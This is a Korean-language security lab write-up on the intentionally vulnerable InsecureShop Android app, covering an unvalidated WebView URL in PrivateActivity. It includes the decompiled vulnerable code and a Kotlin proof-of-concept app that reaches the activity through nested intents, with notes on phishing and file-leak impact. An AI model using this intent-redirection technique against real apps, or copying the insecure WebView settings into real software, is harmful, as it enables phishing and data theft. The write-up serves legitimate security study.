# [InsecureShop] 6. Unprotected Data URIs (보호되지 않은 데이터 URI)

- **취약점 유형:** Unprotected Data URIs
- **사용 도구:** JADX / ADB / Android Studio
- **CWE:** CWE-20 (Improper Input Validation)

---

## 1. Description (문제 개요)

> The untrusted URI's passed via loadUrl method allows attackers to pass arbitrary URL in webview.

PrivateActivity에 Extra로 받은 url을 아무런 검증 없이 webview.loadUrl로 실행시키는 코드가 있습니다.

## 2. 분석 및 풀이 과정

5번 취약점을 진행하다가 PrivateActivity에 “url” Extra를 전달하면 아무 검증 없이 해당 url을 연결시키는 코드를 발견했습니다.

setJavaScriptEnabled(true)와 setAllowUniversalAccessFromFileURLs(true)로 인해 더 취약합니다.

```java
[PrivateActivity]

protected void onCreate(Bundle savedInstanceState) {
    super.onCreate(savedInstanceState);
    setContentView(R.layout.activity_private);
    setSupportActionBar((Toolbar) _$_findCachedViewById(R.id.toolbar));
    setTitle(getString(R.string.webview));
    WebView webview = (WebView) findViewById(R.id.webview);
    Intrinsics.checkExpressionValueIsNotNull(webview, "webview");
    WebSettings settings = webview.getSettings();
    Intrinsics.checkExpressionValueIsNotNull(settings, "webview.settings");
    settings.setJavaScriptEnabled(true);
    WebSettings settings2 = webview.getSettings();
    Intrinsics.checkExpressionValueIsNotNull(settings2, "webview.settings");
    settings2.setLoadWithOverviewMode(true);
    WebSettings settings3 = webview.getSettings();
    Intrinsics.checkExpressionValueIsNotNull(settings3, "webview.settings");
    settings3.setUseWideViewPort(true);
    WebSettings settings4 = webview.getSettings();
    Intrinsics.checkExpressionValueIsNotNull(settings4, "webview.settings");
    settings4.setUserAgentString(this.USER_AGENT);
    WebSettings settings5 = webview.getSettings();
    Intrinsics.checkExpressionValueIsNotNull(settings5, "webview.settings");
    settings5.setAllowUniversalAccessFromFileURLs(true);
    String data = getIntent().getStringExtra("url");
    if (data == null) {
        data = "https://www.insecureshopapp.com";
    }
    webview.loadUrl(data);
    Prefs.INSTANCE.getInstance(this).setData(data);
}
```

5번 취약점에서 진행한 앱에 코드를 추가해서 사용했습니다. PrivateActivity를 부를 때 putExtra를 통해 url값도 같이 넘겼습니다.

```java
[Test App2 - MainActivity.kt]

package com.example.protected_components2

import android.content.Intent
import android.os.Bundle
import android.widget.Button
import androidx.activity.enableEdgeToEdge
import androidx.appcompat.app.AppCompatActivity
import androidx.core.view.ViewCompat
import androidx.core.view.WindowInsetsCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()
        setContentView(R.layout.activity_main)
        ViewCompat.setOnApplyWindowInsetsListener(findViewById(R.id.main)) { v, insets ->
            val systemBars = insets.getInsets(WindowInsetsCompat.Type.systemBars())
            v.setPadding(systemBars.left, systemBars.top, systemBars.right, systemBars.bottom)
            insets
        }

        val button1 = findViewById<Button>(R.id.button1)
        val button2 = findViewById<Button>(R.id.button2)

        button1.setOnClickListener {
            val inner = Intent().apply {
                setClassName("com.insecureshop", "com.insecureshop.PrivateActivity")
                putExtra("url", "https://www.google.com")
            }
            val outer = Intent().apply {
                setClassName("com.insecureshop", "com.insecureshop.WebView2Activity")
                putExtra("extra_intent", inner)
            }
            startActivity(outer)
        }
        button2.setOnClickListener {
            val inner = Intent().apply {
                setClassName("com.insecureshop", "com.insecureshop.PrivateActivity")
                putExtra("url", "https://www.naver.com")
            }
            val outer = Intent().apply {
                setClassName("com.insecureshop", "com.insecureshop.WebView2Activity")
                putExtra("extra_intent", inner)
            }
            startActivity(outer)
        }
    }
}
```

앱 실행 후 “https://www.google.com”을 Extra로 보내는 버튼(google)을 클릭하면 WebView로 구글이 열립니다.

결과 표시 1

![결과 표시 1](images/google.gif)

앱 실행 후 “https://www.naver.com”을 Extra로 보내는 버튼(naver)을 클릭하면 WebView가 Chrome으로 연결되어 네이버가 열립니다.

결과 표시 2

![결과 표시 2](images/naver.gif)

검증되지 않은 url을 검사하지 않고 WebView로 여는 것까지 확인했지만 google은 WebView에서 바로 열리고 naver는 Chrome로 연결시키는 이유는 찾지 못했습니다.

## 3. Impact (파급효과)

**실제로 가능한 것**

- 2번 취약점과 같이 앱 내부에 피싱사이트를 띄울 수 있습니다.

**추가로 가능할 수 있는 것**

- JavaScript가 활성화되어 있어 세션·쿠키 조작, 동적 피싱이 가능합니다.
- 파일 접근 속성이 활성화되어 있어 로컬 파일이 유출될 수 있습니다.

## 4. 회고

**OWASP Mobile Top 10 (2024):** M4 – Insufficient Input/Output Validation (불충분한 입출력 검증)
